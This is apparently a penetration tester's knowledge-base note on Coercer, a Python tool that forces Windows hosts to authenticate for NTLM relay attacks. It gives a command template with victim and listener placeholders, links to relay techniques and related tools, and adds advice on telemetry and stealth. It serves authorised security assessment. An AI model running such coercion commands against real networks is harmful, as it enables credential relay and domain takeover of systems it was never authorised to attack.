---
note_id: AD-T-06
title: "Coercer"
type: tool
impact_tier: tool
canvas_node_id: 71ff99101b70
tags: [active-directory, tool]
---

# Coercer

**Category:** `Coercion`  |  **Platform:** `Python (Linux)`  |  **Repository:** [p0dalirius/Coercer](https://github.com/p0dalirius/Coercer)

---

### Overview & Assessment Role
Multi-protocol coercion. `coercer coerce -u u -p p -t <victim> -l <listener>`. Use before relay; logs heavily.

### Key Commands & Flags
```text
coercer coerce -u u -p p -t <victim> -l <listener>
```

### Operational & Detection Notes
Generates significant network, EDR, or directory telemetry. Scope targets tightly and prefer quieter alternatives or off-host parsing when stealth is required.

### Used By (2 Techniques)
- [[ADCS ESC8 (NTLM relay to CA web enrollment)]]
- [[Coerced authentication to NTLM relay]]

---

## Connections
- **Parent MOC:** [[08 - Offensive & Assessment Toolkit]]
- **Related Tools:** [[DFSCoerce]], [[PetitPotam]], [[mitm6]], [[ShadowCoerce]]
- **Visual Map:** [[AD.canvas]]
